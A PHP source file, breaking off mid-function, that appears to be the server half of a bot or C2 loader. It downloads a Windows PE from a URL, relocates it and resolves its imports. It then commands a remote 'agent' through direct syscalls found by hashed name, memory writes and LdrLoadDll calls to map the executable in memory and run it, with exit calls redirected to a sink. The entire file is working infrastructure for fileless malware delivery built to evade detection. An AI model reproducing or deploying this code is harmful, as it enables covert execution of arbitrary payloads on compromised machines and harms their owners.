<?php
/**
 * SMAP-style server mapper: PE plan, relocs, IAT and syscalls live here.
 * The agent only executes frames (syscall / memcpy / memread / call).
 */

const SMAP_MAGIC = 0x3150414D;
const SMAP_VER = 1;
const SMAP_ARCH = 2;
const SMAP_CHUNK = 32768;
const SMAP_T_HELLO = 1;
const SMAP_T_RESULT = 2;
const SMAP_T_SYSCALL = 10;
const SMAP_T_MEMCPY = 11;
const SMAP_T_MEMREAD = 12;
const SMAP_T_CALL = 14;
const SMAP_T_DONE = 15;
const SMAP_T_ERROR = 16;
const SMAP_T_ACK = 17;
const SMAP_ARG_IMM = 0;
const SMAP_ARG_INOUT = 1;
const SMAP_NT_PROCESS = "18446744073709551615"; // -1 as u64
const SMAP_MEM_CR = 0x3000;
const SMAP_PAGE_RW = 0x04;
const SMAP_PAGE_RO = 0x02;
const SMAP_PAGE_X = 0x10;
const SMAP_PAGE_XR = 0x20;
const SMAP_THREAD_ALL = 0x1FFFFF;

function smap_u16(string $b, int $o): int {
    $p = unpack('v', substr($b, $o, 2));
    return (int)($p[1] ?? 0);
}
function smap_u32(string $b, int $o): int {
    $p = unpack('V', substr($b, $o, 4));
    return (int)($p[1] ?? 0);
}
function smap_u64(string $b, int $o): string {
    $p = unpack('P', substr($b, $o, 8));
    return sprintf('%u', $p[1] ?? 0);
}
function smap_pack16(int $v): string { return pack('v', $v & 0xFFFF); }
function smap_pack32(int $v): string { return pack('V', $v & 0xFFFFFFFF); }
function smap_pack64(string $dec): string {
    if ($dec === '' || $dec === '0') {
        return "\x00\x00\x00\x00\x00\x00\x00\x00";
    }
    if ($dec === '-1' || $dec === '18446744073709551615') {
        return "\xff\xff\xff\xff\xff\xff\xff\xff";
    }
    if (function_exists('gmp_init')) {
        $n = gmp_init($dec, 10);
        $lo = (int)gmp_intval(gmp_and($n, '4294967295'));
        $hi = (int)gmp_intval(gmp_div_q($n, '4294967296'));
        return pack('V2', $lo, $hi);
    }
    if (function_exists('bcmod')) {
        $lo = (int)bcmod($dec, '4294967296');
        $hi = (int)bcdiv($dec, '4294967296', 0);
        return pack('V2', $lo, $hi);
    }
    return pack('P', (int)$dec);
}
function smap_add64(string $a, int $b): string {
    if (function_exists('gmp_add')) {
        return gmp_strval(gmp_add($a, (string)$b));
    }
    if (function_exists('bcadd')) {
        return bcadd($a, (string)$b, 0);
    }
    return (string)((int)$a + $b);
}

function smap_fnv1a32(string $s): int {
    $h = 2166136261;
    $n = strlen($s);
    for ($i = 0; $i < $n; $i++) {
        $h ^= ord($s[$i]);
        $h = ($h * 16777619) & 0xFFFFFFFF;
    }
    return $h;
}

function smap_frame(int $typ, string $payload): string {
    return smap_pack32(1 + strlen($payload)) . chr($typ & 0xFF) . $payload;
}

function smap_enc_error(int $code, string $msg): string {
    return smap_frame(SMAP_T_ERROR, smap_pack32($code) . smap_pack16(strlen($msg)) . $msg);
}

function smap_enc_syscall(int $id, int $ssn, array $args): string {
    $p = smap_pack32($id) . smap_pack16($ssn) . chr(count($args)) . "\x00";
    foreach ($args as $a) {
        $p .= chr((int)$a[0]) . smap_pack64((string)$a[1]);
    }
    return smap_frame(SMAP_T_SYSCALL, $p);
}

function smap_enc_memcpy(int $id, string $dest, string $data): string {
    return smap_frame(SMAP_T_MEMCPY, smap_pack32($id) . smap_pack64($dest) . smap_pack32(strlen($data)) . $data);
}

function smap_enc_memread(int $id, string $src, int $n): string {
    return smap_frame(SMAP_T_MEMREAD, smap_pack32($id) . smap_pack64($src) . smap_pack32($n));
}

function smap_enc_call(int $id, string $entry, array $args): string {
    $p = smap_pack32($id) . smap_pack64($entry) . chr(count($args)) . "\x00";
    foreach ($args as $a) {
        $p .= chr((int)$a[0]) . smap_pack64((string)$a[1]);
    }
    return smap_frame(SMAP_T_CALL, $p);
}

function smap_dec_result(string $p): ?array {
    if (strlen($p) < 18) {
        return null;
    }
    $n = smap_u16($p, 16);
    $off = 18;
    $inout = [];
    if ($off + $n * 8 + 4 > strlen($p)) {
        return null;
    }
    for ($i = 0; $i < $n; $i++) {
        $inout[] = smap_u64($p, $off);
        $off += 8;
    }
    $bl = smap_u32($p, $off);
    $off += 4;
    $blob = '';
    if ($bl > 0 && $off + $bl <= strlen($p)) {
        $blob = substr($p, $off, $bl);
    }
    return [
        'id' => smap_u32($p, 0),
        'status' => smap_u32($p, 4),
        'retval' => smap_u64($p, 8),
        'inout' => $inout,
        'blob' => $blob,
    ];
}

function smap_dec_hello(string $p): ?array {
    if (strlen($p) < 30) {
        return null;
    }
    $h = [
        'magic' => smap_u32($p, 0),
        'ver' => smap_u16($p, 4),
        'arch' => smap_u16($p, 6),
        'sink' => smap_u64($p, 20),
        'ssn' => [],
        'mod' => [],
    ];
    if ($h['magic'] !== SMAP_MAGIC || $h['ver'] !== SMAP_VER || $h['arch'] !== SMAP_ARCH) {
        return null;
    }
    $off = 28;
    $ns = smap_u16($p, $off);
    $off += 2;
    for ($i = 0; $i < $ns; $i++) {
        if ($off + 6 > strlen($p)) {
            return null;
        }
        $h['ssn'][smap_u32($p, $off)] = smap_u16($p, $off + 4);
        $off += 6;
    }
    $nm = smap_u16($p, $off);
    $off += 2;
    for ($i = 0; $i < $nm; $i++) {
        if ($off + 1 > strlen($p)) {
            return null;
        }
        $nl = ord($p[$off]);
        $off++;
        if ($off + $nl + 16 > strlen($p)) {
            return null;
        }
        $name = strtolower(substr($p, $off, $nl));
        $off += $nl;
        $base = smap_u64($p, $off);
        $off += 8;
        $sz = smap_u64($p, $off);
        $off += 8;
        $h['mod'][$name] = ['base' => $base, 'size' => $sz];
        if (!str_ends_with($name, '.dll')) {
            $h['mod'][$name . '.dll'] = $h['mod'][$name];
        }
    }
    return $h;
}

function smap_ssn(array $hello, string $name): int {
    $k = smap_fnv1a32($name);
    return (int)($hello['ssn'][$k] ?? 0);
}

function smap_mod(array $hello, string $name): ?array {
    $n = strtolower($name);
    if (isset($hello['mod'][$n])) {
        return $hello['mod'][$n];
    }
    if (!str_ends_with($n, '.dll') && isset($hello['mod'][$n . '.dll'])) {
        return $hello['mod'][$n . '.dll'];
    }
    return null;
}

function smap_root(): string {
    $d = dirname(__DIR__) . '/storage/smap';
    if (!is_dir($d)) {
        @mkdir($d, 0755, true);
    }
    return $d;
}

function smap_sess_dir(string $aid, string $jid): string {
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $aid) ?? '';
    $jid = preg_replace('/[^0-9]/', '', $jid) ?? '';
    return smap_root() . '/' . $aid . '_' . $jid;
}

function smap_pe_load(string $raw): ?array {
    if (strlen($raw) < 0x200 || $raw[0] !== 'M' || $raw[1] !== 'Z') {
        return null;
    }
    $e = smap_u32($raw, 0x3C);
    if ($e + 0x88 > strlen($raw) || substr($raw, $e, 2) !== 'PE') {
        return null;
    }
    $magic = smap_u16($raw, $e + 24);
    if ($magic !== 0x20B) {
        return null;
    }
    $opt = $e + 24;
    $imgSize = smap_u32($raw, $opt + 56);
    $hdrSize = smap_u32($raw, $opt + 60);
    $entry = smap_u32($raw, $opt + 16);
    $orig = smap_u64($raw, $opt + 24);
    $nsec = smap_u16($raw, $e + 6);
    $optSz = smap_u16($raw, $e + 20);
    $char = smap_u16($raw, $e + 22);
    if ($imgSize < $hdrSize || $imgSize > 64 * 1048576) {
        return null;
    }
    $buf = str_repeat("\0", $imgSize);
    $copy = min($hdrSize, strlen($raw), $imgSize);
    $buf = substr_replace($buf, substr($raw, 0, $copy), 0, $copy);
    $sec0 = $e + 24 + $optSz;
    $secs = [];
    for ($i = 0; $i < $nsec; $i++) {
        $s = $sec0 + $i * 40;
        if ($s + 40 > strlen($raw)) {
            break;
        }
        $va = smap_u32($raw, $s + 12);
        $vsz = smap_u32($raw, $s + 8);
        $rawsz = smap_u32($raw, $s + 16);
        $ptr = smap_u32($raw, $s + 20);
        $ch = smap_u32($raw, $s + 36);
        $n = $rawsz;
        if ($vsz > 0 && $n > $vsz) {
            $n = $vsz;
        }
        if ($va < $imgSize && $ptr < strlen($raw) && $n > 0) {
            if ($va + $n > $imgSize) {
                $n = $imgSize - $va;
            }
            if ($ptr + $n > strlen($raw)) {
                $n = strlen($raw) - $ptr;
            }
            $buf = substr_replace($buf, substr($raw, $ptr, $n), $va, $n);
        }
        $secs[] = ['va' => $va, 'vsz' => $vsz ?: $rawsz, 'ch' => $ch];
    }
    $ddRel = $opt + 112 + 5 * 8;
    $relVa = smap_u32($raw, $ddRel);
    $relSz = smap_u32($raw, $ddRel + 4);
    $ddImp = $opt + 112 + 1 * 8;
    $impVa = smap_u32($raw, $ddImp);
    $impSz = smap_u32($raw, $ddImp + 4);
    $imps = [];
    if ($impVa && $impSz) {
        $off = $impVa;
        while ($off + 20 <= $imgSize) {
            $origTh = smap_u32($buf, $off);
            $nameRva = smap_u32($buf, $off + 12);
            $first = smap_u32($buf, $off + 16);
            if (!$origTh && !$nameRva && !$first) {
                break;
            }
            $dll = '';
            if ($nameRva < $imgSize) {
                $dll = strtolower((string)strstr(substr($buf, $nameRva, 80), "\0", true));
            }
            $thunk = $origTh ?: $first;
            $iat = $first;
            while ($thunk + 8 <= $imgSize && $iat + 8 <= $imgSize) {
                $ent = smap_u64($buf, $thunk);
                if ($ent === '0') {
                    break;
                }
                $byOrd = (ord($buf[$thunk + 7]) & 0x80) !== 0;
                $fn = '';
                $ord = 0;
                if ($byOrd) {
                    $ord = (int)gmp_intval(gmp_and($ent, '65535'));
                } else {
                    $hint = ((int)$ent) + 2;
                    if ($hint > 0 && $hint < $imgSize) {
                        $fn = (string)strstr(substr($buf, $hint, 96), "\0", true);
                    }
                }
                $imps[] = ['dll' => $dll, 'iat' => $iat, 'fn' => $fn, 'ord' => $ord, 'term' => smap_is_term($fn)];
                $thunk += 8;
                $iat += 8;
            }
            $off += 20;
        }
    }
    return [
        'buf' => $buf,
        'size' => $imgSize,
        'hdr' => $hdrSize,
        'entry' => $entry,
        'orig' => $orig,
        'dll' => ($char & 0x2000) !== 0,
        'rel_va' => $relVa,
        'rel_sz' => $relSz,
        'sec' => $secs,
        'imp' => $imps,
    ];
}

function smap_is_term(string $fn): bool {
    return $fn === 'ExitProcess' || $fn === 'TerminateProcess'
        || $fn === 'RtlExitUserProcess' || $fn === 'NtTerminateProcess'
        || $fn === 'exit' || $fn === '_exit' || $fn === '_cexit' || $fn === '_c_exit'
        || $fn === 'abort' || $fn === 'quick_exit' || $fn === 'corExitProcess'
        || $fn === 'terminate';
}

function smap_log(string $msg): void {
    @file_put_contents(smap_root() . '/last.log', date('c') . ' ' . $msg . "\n", FILE_APPEND);
}

function smap_is_apiset(string $dll): bool {
    $n = strtolower($dll);
    return str_starts_with($n, 'api-ms-') || str_starts_with($n, 'ext-ms-');
}

function smap_apiset_hosts(string $dll): array {
    $n = strtolower($dll);
    if (str_contains($n, '-crt-') || str_contains($n, 'ucrt')) {
        return ['ucrtbase.dll'];
    }
    if (str_starts_with($n, 'api-ms-win-core-') || str_starts_with($n, 'api-ms-win-security-')
        || str_starts_with($n, 'api-ms-win-eventing-')) {
        return ['kernelbase.dll', 'kernel32.dll'];
    }
    return ['kernelbase.dll', 'ucrtbase.dll', 'kernel32.dll'];
}

function smap_dll_key(string $dll): string {
    $n = strtolower($dll);
    return str_ends_with($n, '.dll') ? $n : $n . '.dll';
}

function smap_apply_relocs(string &$buf, int $imgSize, int $relVa, int $relSz, string $orig, string $base): void {
    if (!$relVa || !$relSz) {
        return;
    }
    $off = $relVa;
    $end = min($relVa + $relSz, $imgSize);
    $useGmp = function_exists('gmp_init');
    $deltaG = $useGmp ? gmp_sub($base, $orig) : null;
    $deltaI = $useGmp ? 0 : ((int)$base - (int)$orig);
    while ($off + 8 <= $end) {
        $va = smap_u32($buf, $off);
        $block = smap_u32($buf, $off + 4);
        if ($block < 8) {
            break;
        }
        $entries = intdiv($block - 8, 2);
        $p = $off + 8;
        for ($i = 0; $i < $entries && $p + 2 <= $end; $i++) {
            $ent = smap_u16($buf, $p);
            $p += 2;
            $typ = $ent >> 12;
            $rel = $va + ($ent & 0xFFF);
            if ($typ === 10 && $rel + 8 <= $imgSize) {
                if ($useGmp) {
                    $v = gmp_init(smap_u64($buf, $rel), 10);
                    $buf = substr_replace($buf, smap_pack64(gmp_strval(gmp_add($v, $deltaG))), $rel, 8);
                } else {
                    $cur = unpack('P', substr($buf, $rel, 8));
                    $buf = substr_replace($buf, pack('P', ((int)($cur[1] ?? 0)) + $deltaI), $rel, 8);
                }
            } elseif ($typ === 3 && $rel + 4 <= $imgSize) {
                $v = smap_u32($buf, $rel);
                if ($useGmp) {
                    $nv = (int)gmp_intval(gmp_and(gmp_add($v, $deltaG), '4294967295'));
                } else {
                    $nv = ($v + $deltaI) & 0xFFFFFFFF;
                }
                $buf = substr_replace($buf, smap_pack32($nv), $rel, 4);
            }
        }
        $off += $block;
    }
}

function smap_sec_prot(int $ch): int {
    $x = ($ch & 0x20000000) !== 0;
    $w = ($ch & 0x80000000) !== 0;
    $r = ($ch & 0x40000000) !== 0;
    if ($x) {
        return SMAP_PAGE_XR;
    }
    if ($w) {
        return SMAP_PAGE_RW;
    }
    if ($r) {
        return SMAP_PAGE_RO;
    }
    return 0x01;
}

function smap_parse_exports(string $hdr, string $dir, string $modBase, int $expRva): array {
    if (strlen($dir) < 40) {
        return [];
    }
    $nNames = smap_u32($dir, 24);
    $addrFuncs = smap_u32($dir, 28);
    $addrNames = smap_u32($dir, 32);
    $addrOrds = smap_u32($dir, 36);
    $tab = [];
    for ($i = 0; $i < $nNames && $i < 8192; $i++) {
        $nr = $addrNames - $expRva + $i * 4;
        $or = $addrOrds - $expRva + $i * 2;
        if ($nr + 4 > strlen($dir) || $or + 2 > strlen($dir)) {
            break;
        }
        $nameRva = smap_u32($dir, $nr);
        $ord = smap_u16($dir, $or);
        $nameOff = $nameRva - $expRva;
        if ($nameOff < 0 || $nameOff >= strlen($dir)) {
            continue;
        }
        $fn = (string)strstr(substr($dir, $nameOff, 96), "\0", true);
        $fo = $addrFuncs - $expRva + $ord * 4;
        if ($fo + 4 > strlen($dir) || $fn === '') {
            continue;
        }
        $rva = smap_u32($dir, $fo);
        if ($rva >= $expRva && $rva < $expRva + strlen($dir)) {
            $fwd = (string)strstr(substr($dir, $rva - $expRva, 128), "\0", true);
            $tab[$fn] = ['fwd' => $fwd];
        } else {
            $tab[$fn] = smap_add64($modBase, $rva);
        }
    }
    return $tab;
}

function smap_cache_path(string $url): string {
    return smap_root() . '/cache/' . sha1($url) . '.bin';
}

function smap_prefetch(string $url): bool {
    if (!preg_match('#^https?://#i', $url)) {
        return false;
    }
    $path = smap_cache_path($url);
    if (is_file($path) && filesize($path) > 0x200) {
        return true;
    }
    $raw = smap_fetch_pe($url);
    if ($raw === null) {
        return false;
    }
    $dir = dirname($path);
    if (!is_dir($dir)) {
        @mkdir($dir, 0755, true);
    }
    return @file_put_contents($path, $raw) !== false;
}

function smap_fetch_pe(string $url): ?string {
    if (!function_exists('cfmd_public_http_url') || !cfmd_public_http_url($url)) {
        return null;
    }
    $limit = 80 * 1048576;
    $buf = function_exists('bot_http_get_prefix')
        ? (string)bot_http_get_prefix($url, $limit, 0, 90)
        : '';
    if ((strlen($buf) < 0x200 || $buf[0] !== 'M') && is_file('/usr/bin/curl')) {
        $tmp = sys_get_temp_dir() . '/smap_' . sha1($url) . '.bin';
        $cmd = '/usr/bin/curl -fsS --max-time 90 -A Mozilla/5.0 -o ' . escapeshellarg($tmp) . ' ' . escapeshellarg($url);
        @exec($cmd);
        if (is_file($tmp)) {
            $buf = (string)file_get_contents($tmp);
            @unlink($tmp);
        }
    }
    if (strlen($buf) < 0x200 || $buf[0] !== 'M' || $buf[1] !== 'Z') {
        return null;
    }
    return $buf;
}

function smap_save(string $dir, array $st, ?string $buf = null): void {
    if (!is_dir($dir)) {
        @mkdir($dir, 0755, true);
    }
    if ($buf !== null && $buf !== '') {
        @file_put_contents($dir . '/img.bin', $buf);
    }
    unset($st['buf'], $st['hdr_blob']);
    @file_put_contents($dir . '/st.json', json_encode($st, JSON_UNESCAPED_SLASHES));
}

function smap_load(string $dir): ?array {
    $j = is_file($dir . '/st.json') ? json_decode((string)file_get_contents($dir . '/st.json'), true) : null;
    if (!is_array($j)) {
        return null;
    }
    if (is_file($dir . '/img.bin')) {
        $j['buf'] = (string)file_get_contents($dir . '/img.bin');
    }
    return $j;
}

function smap_next_id(array &$st): int {
    $st['id'] = (int)($st['id'] ?? 1) + 1;
    return (int)$st['id'];
}

function smap_start(string $dir, array $hello, string $url): string {
    $local = $dir . '/pe.bin';
    $cache = $url !== '' ? smap_cache_path($url) : '';
    $raw = '';
    if (is_file($local) && filesize($local) > 0x200) {
        $raw = (string)file_get_contents($local);
    } elseif ($cache !== '' && is_file($cache) && filesize($cache) > 0x200) {
        $raw = (string)file_get_contents($cache);
    } elseif ($url !== '') {
        $raw = (string)(smap_fetch_pe($url) ?? '');
    }
    if (strlen($raw) < 0x200 || $raw[0] !== 'M' || $raw[1] !== 'Z') {
        smap_log('pe missing url=' . $url);
        return smap_enc_error(1, 'pe');
    }
    if ($cache !== '' && !is_file($cache)) {
        $cd = dirname($cache);
        if (!is_dir($cd)) {
            @mkdir($cd, 0755, true);
        }
        @file_put_contents($cache, $raw);
    }
    $img = smap_pe_load($raw);
    if ($img === null) {
        return smap_enc_error(1, 'pe32');
    }
    $ssn = smap_ssn($hello, 'NtAllocateVirtualMemory');
    if ($ssn === 0) {
        return smap_enc_error(2, 'ssn');
    }
    $st = [
        'hello' => $hello,
        'step' => 'alloc',
        'id' => 1,
        'size' => $img['size'],
        'hdr' => $img['hdr'],
        'entry' => $img['entry'],
        'orig' => $img['orig'],
        'dll' => $img['dll'] ? 1 : 0,
        'rel_va' => $img['rel_va'],
        'rel_sz' => $img['rel_sz'],
        'sec' => $img['sec'],
        'imp' => $img['imp'],
        'exports' => [],
        'exp_dlls' => [],
        'base' => '0',
        'off' => 0,
        'si' => 0,
        'wait' => 2,
    ];
    $id = smap_next_id($st);
    $st['wait'] = $id;
    smap_save($dir, $st, $img['buf']);
    return smap_enc_syscall($id, $ssn, [
        [SMAP_ARG_IMM, SMAP_NT_PROCESS],
        [SMAP_ARG_INOUT, '0'],
        [SMAP_ARG_IMM, '0'],
        [SMAP_ARG_INOUT, (string)$img['size']],
        [SMAP_ARG_IMM, (string)SMAP_MEM_CR],
        [SMAP_ARG_IMM, (string)SMAP_PAGE_RW],
    ]);
}

function smap_exp_lookup(array $st, string $dll, string $fn, int $depth = 0) {
    if ($fn === '' || $depth > 6) {
        return null;
    }
    if (smap_is_apiset($dll)) {
        foreach (smap_apiset_hosts($dll) as $host) {
            $got = smap_exp_lookup($st, $host, $fn, $depth + 1);
            if (is_string($got) && $got !== '0') {
                return $got;
            }
        }
        foreach ($st['exports'] as $mod => $tab) {
            if (!is_array($tab) || smap_is_apiset((string)$mod)) {
                continue;
            }
            $val = $tab[$fn] ?? null;
            if (is_string($val) && $val !== '0') {
                return $val;
            }
        }
        return null;
    }
    $n = strtolower($dll);
    $tab = $st['exports'][$n] ?? null;
    if ($tab === null && !str_ends_with($n, '.dll')) {
        $tab = $st['exports'][$n . '.dll'] ?? null;
    }
    if (!is_array($tab) || !isset($tab[$fn])) {
        if ($n === 'kernel32.dll' || $n === 'kernel32') {
            $alt = smap_exp_lookup($st, 'kernelbase.dll', $fn, $depth + 1);
            if (is_string($alt) && $alt !== '0') {
                return $alt;
            }
            return smap_exp_lookup($st, 'ntdll.dll', 'Rtl' . $fn, $depth + 1);
        }
        return null;
    }
    $val = $tab[$fn];
    if (is_array($val) && !empty($val['fwd'])) {
        $fwd = (string)$val['fwd'];
        $dot = strrpos($fwd, '.');
        if ($dot === false) {
            return null;
        }
        $mod = substr($fwd, 0, $dot);
        $name = substr($fwd, $dot + 1);
        if ($name !== '' && $name[0] === '#') {
            return null;
        }
        $got = smap_exp_lookup($st, $mod, $name, $depth + 1);
        if (is_string($got) && $got !== '0') {
            return $got;
        }
        $got = smap_exp_lookup($st, 'ntdll.dll', $name, $depth + 1);
        if (is_string($got) && $got !== '0') {
            return $got;
        }
        $got = smap_exp_lookup($st, 'kernelbase.dll', $fn, $depth + 1);
        if (is_string($got) && $got !== '0') {
            return $got;
        }
        return smap_exp_lookup($st, 'ntdll.dll', 'Rtl' . $fn, $depth + 1);
    }
    return is_string($val) ? $val : null;
}

function smap_fwd_missing(array $st): array {
    $need = [];
    foreach ($st['exports'] as $tab) {
        if (!is_array($tab)) {
            continue;
        }
        foreach ($tab as $val) {
            if (!is_array($val) || empty($val['fwd'])) {
                continue;
            }
            $fwd = (string)$val['fwd'];
            $dot = strrpos($fwd, '.');
            if ($dot === false) {
                continue;
            }
            $mod = strtolower(substr($fwd, 0, $dot));
            if ($mod !== '' && !str_ends_with($mod, '.dll')) {
                $mod .= '.dll';
            }
            if (smap_is_apiset($mod)) {
                continue;
            }
            if (!isset($st['exports'][$mod]) && !isset($st['exports'][substr($mod, 0, -4)])) {
                $need[$mod] = true;
            }
        }
    }
    return array_keys($need);
}

function smap_patch_iat(array &$st): string {
    $buf = $st['buf'] ?? '';
    $hello = $st['hello'];
    $sink = (string)($hello['sink'] ?? '0');
    foreach ($st['imp'] as $im) {
        $addr = '0';
        if ((string)($im['fn'] ?? '') === '') {
            continue;
        }
        if (!empty($im['term']) && $sink !== '0') {
            $addr = $sink;
        } else {
            $got = smap_exp_lookup($st, (string)$im['dll'], (string)$im['fn']);
            if (is_string($got) && $got !== '0') {
                $addr = $got;
            }
        }
        if ($addr === '0') {
            return (string)($im['dll'] ?? '') . '!' . (string)($im['fn'] ?? '');
        }
        if ($im['iat'] + 8 <= strlen($buf)) {
            $buf = substr_replace($buf, smap_pack64($addr), $im['iat'], 8);
        }
    }
    $st['buf'] = $buf;
    return '';
}

function smap_advance(string $dir, array $st, ?array $res): string {
    $step = (string)($st['step'] ?? '');
    if ($res && (int)($res['id'] ?? 0) !== (int)($st['wait'] ?? 0)) {
        return smap_enc_error(3, 'id');
    }
    if ($step === 'alloc') {
        if (!$res || (int)$res['status'] !== 0 || empty($res['inout'][0]) || $res['inout'][0] === '0') {
            return smap_enc_error(4, 'alloc');
        }
        $st['base'] = $res['inout'][0];
        smap_apply_relocs($st['buf'], (int)$st['size'], (int)$st['rel_va'], (int)$st['rel_sz'], (string)$st['orig'], $st['base']);
        $need = [
            'ntdll.dll' => true,
            'kernel32.dll' => true,
            'kernelbase.dll' => true,
        ];
        foreach ($st['imp'] as $im) {
            if ($im['fn'] === '' || !empty($im['term'])) {
                continue;
            }
            $dll = (string)$im['dll'];
            if (smap_is_apiset($dll)) {
                foreach (smap_apiset_hosts($dll) as $h) {
                    $need[$h] = true;
                }
                continue;
            }
            $need[smap_dll_key($dll)] = true;
        }
        $st['exp_dlls'] = array_keys($need);
        $st['step'] = 'exp';
        smap_save($dir, $st, $st['buf']);
        return smap_exp_next($dir, $st);
    }
    if ($step === 'exp_hdr') {
        $blob = (string)($res['blob'] ?? '');
        if (strlen($blob) < 0x40 || $blob[0] !== 'M') {
            array_shift($st['exp_dlls']);
            $st['step'] = 'exp';
            smap_save($dir, $st, $st['buf']);
            return smap_exp_next($dir, $st);
        }
        $e = smap_u32($blob, 0x3C);
        $need = $e + 0x90;
        $dll = $st['exp_cur'] ?? '';
        $mod = smap_mod($st['hello'], $dll);
        if ($need > strlen($blob) && $mod) {
            $id = smap_next_id($st);
            $st['wait'] = $id;
            $st['step'] = 'exp_hdr2';
            $st['lfanew'] = $e;
            smap_save($dir, $st, $st['buf']);
            return smap_enc_memread($id, $mod['base'], $need + 0x80);
        }
        $st['hdr_blob'] = base64_encode($blob);
        return smap_exp_dir($dir, $st, $blob);
    }
    if ($step === 'exp_hdr2') {
        return smap_exp_dir($dir, $st, (string)($res['blob'] ?? ''));
    }
    if ($step === 'exp_dir') {
        $dll = $st['exp_cur'] ?? '';
        $mod = smap_mod($st['hello'], $dll);
        $dirb = (string)($res['blob'] ?? '');
        if ($mod && $dirb !== '') {
            $st['exports'][$dll] = smap_parse_exports('', $dirb, $mod['base'], (int)($st['exp_rva'] ?? 0));
        }
        array_shift($st['exp_dlls']);
        $st['step'] = 'exp';
        smap_save($dir, $st, $st['buf']);
        return smap_exp_next($dir, $st);
    }
    if (str_starts_with($step, 'load_') && smap_is_apiset((string)($st['exp_cur'] ?? ''))) {
        if (!empty($st['exp_dlls'])) {
            array_shift($st['exp_dlls']);
        }
        $st['step'] = 'exp';
        smap_save($dir, $st);
        return smap_exp_next($dir, $st);
    }
    if ($step === 'load_alloc') {
        if (!$res || (int)$res['status'] !== 0 || empty($res['inout'][0]) || $res['inout'][0] === '0') {
            return smap_enc_error(6, 'load');
        }
        $st['scratch'] = $res['inout'][0];
        return smap_load_send_name($dir, $st);
    }
    if ($step === 'load_copy') {
        return smap_load_call($dir, $st);
    }
    if ($step === 'load_call') {
        if (!$res || (string)($res['retval'] ?? '0') !== '0') {
            smap_log('LdrLoadDll fail ' . ($st['exp_cur'] ?? '') . ' nt=' . ($res['retval'] ?? '?'));
            return smap_enc_error(6, 'load');
        }
        $id = smap_next_id($st);
        $st['wait'] = $id;
        $st['step'] = 'load_read';
        smap_save($dir, $st);
        return smap_enc_memread($id, smap_add64((string)$st['scratch'], 0x400), 8);
    }
    if ($step === 'load_read') {
        $blob = (string)($res['blob'] ?? '');
        $base = strlen($blob) >= 8 ? smap_u64($blob, 0) : '0';
        $dll = strtolower((string)($st['exp_cur'] ?? ''));
        if ($base === '0') {
            return smap_enc_error(6, 'load');
        }
        $st['hello']['mod'][$dll] = ['base' => $base, 'size' => '0'];
        if (!str_ends_with($dll, '.dll')) {
            $st['hello']['mod'][$dll . '.dll'] = $st['hello']['mod'][$dll];
        }
        $st['step'] = 'exp';
        smap_save($dir, $st);
        return smap_exp_next($dir, $st);
    }
    if ($step === 'copy') {
        $st['off'] = (int)$st['off'] + SMAP_CHUNK;
        return smap_copy_next($dir, $st);
    }
    if ($step === 'prot') {
        $st['si'] = (int)$st['si'] + 1;
        return smap_prot_next($dir, $st);
    }
    if ($step === 'run') {
        if ($res && (int)$res['status'] !== 0 && empty($st['dll'])) {
            $entry = smap_add64($st['base'], (int)$st['entry']);
            $id = smap_next_id($st);
            $st['wait'] = $id;
            $st['step'] = 'run_call';
            smap_save($dir, $st);
            return smap_enc_call($id, $entry, []);
        }
        smap_save($dir, ['step' => 'done', 'base' => $st['base'], 'hello' => $st['hello'], 'id' => $st['id'], 'wait' => 0]);
        return smap_frame(SMAP_T_DONE, '');
    }
    if ($step === 'run_call') {
        smap_save($dir, ['step' => 'done', 'base' => $st['base'], 'hello' => $st['hello'], 'id' => $st['id'], 'wait' => 0]);
        return smap_frame(SMAP_T_DONE, '');
    }
    return smap_enc_error(5, 'step');
}

function smap_exp_dir(string $dir, array $st, string $hdr): string {
    $dll = $st['exp_cur'] ?? '';
    $mod = smap_mod($st['hello'], $dll);
    if (!$mod || strlen($hdr) < 0x40) {
        array_shift($st['exp_dlls']);
        $st['step'] = 'exp';
        smap_save($dir, $st, $st['buf']);
        return smap_exp_next($dir, $st);
    }
    $e = smap_u32($hdr, 0x3C);
    $opt = $e + 24;
    if ($opt + 120 > strlen($hdr)) {
        array_shift($st['exp_dlls']);
        $st['step'] = 'exp';
        smap_save($dir, $st, $st['buf']);
        return smap_exp_next($dir, $st);
    }
    $expRva = smap_u32($hdr, $opt + 112);
    $expSz = smap_u32($hdr, $opt + 116);
    if ($expRva === 0 || $expSz < 40) {
        array_shift($st['exp_dlls']);
        $st['step'] = 'exp';
        smap_save($dir, $st, $st['buf']);
        return smap_exp_next($dir, $st);
    }
    if ($expSz > 1048576) {
        $expSz = 1048576;
    }
    $id = smap_next_id($st);
    $st['wait'] = $id;
    $st['step'] = 'exp_dir';
    $st['exp_rva'] = $expRva;
    smap_save($dir, $st, $st['buf']);
    return smap_enc_memread($id, smap_add64($mod['base'], $expRva), $expSz);
}

function smap_utf16le(string $s): string {
    $o = '';
    $n = strlen($s);
    for ($i = 0; $i < $n; $i++) {
        $o .= $s[$i] . "\x00";
    }
    return $o . "\x00\x00";
}

function smap_load_send_name(string $dir, array $st): string {
    $dll = (string)($st['exp_cur'] ?? '');
    $scratch = (string)($st['scratch'] ?? '0');
    $w = smap_utf16le($dll);
    $wbuf = smap_add64($scratch, 16);
    $len = strlen($w) - 2;
    $hdr = pack('v', $len) . pack('v', $len + 2) . "\x00\x00\x00\x00" . smap_pack64($wbuf);
    $blob = $hdr . $w;
    $id = smap_next_id($st);
    $st['wait'] = $id;
    $st['step'] = 'load_copy';
    smap_save($dir, $st);
    return smap_enc_memcpy($id, $scratch, $blob);
}

function smap_load_call(string $dir, array $st): string {
    $ldr = smap_exp_lookup($st, 'ntdll.dll', 'LdrLoadDll');
    if (!$ldr || $ldr === '0') {
        return smap_enc_error(6, 'ldr');
    }
    $scratch = (string)$st['scratch'];
    $id = smap_next_id($st);
    $st['wait'] = $id;
    $st['step'] = 'load_call';
    smap_save($dir, $st);
    return smap_enc_call($id, $ldr, [
        [SMAP_ARG_IMM, '0'],
        [SMAP_ARG_IMM, '0'],
        [SMAP_ARG_IMM, $scratch],
        [SMAP_ARG_IMM, smap_add64($scratch, 0x400)],
    ]);
}

function smap_load_begin(string $dir, array $st, string $dll): string {
    $st['exp_cur'] = $dll;
    if (!empty($st['scratch']) && $st['scratch'] !== '0') {
        return smap_load_send_name($dir, $st);
    }
    $ssn = smap_ssn($st['hello'], 'NtAllocateVirtualMemory');
    if ($ssn === 0) {
        return smap_enc_error(2, 'ssn');
    }
    $id = smap_next_id($st);
    $st['wait'] = $id;
    $st['step'] = 'load_alloc';
    smap_save($dir, $st);
    return smap_enc_syscall($id, $ssn, [
